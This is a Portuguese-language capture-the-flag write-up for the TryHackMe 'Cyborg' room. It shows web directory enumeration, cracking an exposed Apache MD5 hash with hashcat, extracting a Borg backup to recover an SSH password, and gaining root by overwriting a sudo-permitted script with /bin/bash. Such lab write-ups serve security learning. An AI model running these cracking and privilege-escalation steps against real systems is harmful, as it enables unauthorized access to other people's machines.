# Cyborg — TryHackMe

- **Plataforma:** TryHackMe
- **Link:** https://tryhackme.com/r/room/cyborgt8
- **Objetivo:** Obter acesso inicial, escalar privilégios e capturar as flags.
- **Data estimada:** Abril/2024

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` e identifiquei as seguintes portas abertas:

```text
22/tcp  SSH
80/tcp  HTTP
```

## 2. Enumeração Web

Acessando a porta `80`, encontrei a página padrão do Apache. Rodei então o `dirsearch`:

```bash
dirsearch -e php,asp,aspx,pl,js,html,xml,txt,pdf,jpg,png -u <URL_DO_SITE> -w /usr/share/dirb/wordlists/big.txt -t 100 -r -F -R 2 -f 2>/dev/null
```

Diretórios e arquivos interessantes encontrados:

- `http://10.10.16.169/admin/`
- `http://10.10.16.169/admin/admin.html`
- `http://10.10.16.169/etc/`
- `http://10.10.16.169/etc/squid/`
- `http://10.10.16.169/etc/squid/passwd`

A partir dessas páginas, obtive:

```text
Nomes dos administradores:
- Josh
- Adam
- Alex
```

E o hash encontrado em `/etc/squid/passwd`:

```text
music_archive:$apr1$BpZ.Q.1m$F0qqPwHSOG50URuOVQTTn.
```

## 3. Quebra do Hash e Extração do Backup (BorgBackup)

No site, havia também uma opção para baixar um diretório contendo um `README.txt`:

```text
This is a Borg Backup repository.
See https://borgbackup.readthedocs.io/
```

O **BorgBackup** (`borg`) é uma ferramenta de backup com deduplicação, compressão e criptografia. Para listar e extrair arquivos do repositório, utilizam-se:

```bash
borg list <caminho_para_o_repositorio>
borg extract <caminho_para_o_repositorio>::<arquivo_alvo>
```

Ao listar o repositório, encontrei o arquivo `music_archive`, protegido por senha. Para identificar o tipo do hash obtido em `/etc/squid/passwd`, salvei-o em `pass.txt` e executei o `hashid`:

```bash
hashid pass.txt
```

Saída:

```text
--File 'pass.txt'--
Analyzing '$apr1$BpZ.Q.1m$F0qqPwHSOG50URuOVQTTn.'
[+] MD5(APR)
[+] Apache MD5
--End of file 'pass.txt'--
```

Consultando a [wiki do Hashcat](https://hashcat.net/wiki/doku.php?id=hashcat), identifiquei o modo `1600` (`Apache $apr1$ MD5`) e quebrei o hash com Attack Mode `0` (*straight/wordlist*):

```bash
hashcat --force -m 1600 -a 0 pass.txt /usr/share/wordlists/rockyou.txt
```

A senha encontrada foi `squidward`.

Utilizando essa senha para extrair o backup `music_archive`, explorei os arquivos e encontrei um `.txt` com a senha do usuário `alex`:

```text
S3cretP@s3
```

## 4. Acesso Inicial (SSH)

Acessei o SSH com o usuário `alex` e a senha `S3cretP@s3`, capturando a primeira flag:

- **Flag de usuário:** `<FLAG_REDACTED>`

## 5. Escalação de Privilégios

Verifiquei os comandos permitidos com `sudo`:

```bash
sudo -l
```

O usuário podia executar o script `backup.sh` como `root`. Localizei o arquivo com `whereis backup.sh` e, ao rodar `ls -la`, percebi que o próprio usuário `alex` era o dono do script.

Alterei as permissões, substituí o conteúdo por `/bin/bash` e executei com `sudo`:

```bash
chmod 777 backup.sh
echo "/bin/bash" > backup.sh
sudo <caminho>/backup.sh
```

Com acesso `root`, capturei a última flag:

- **Flag de root:** `<FLAG_REDACTED>`
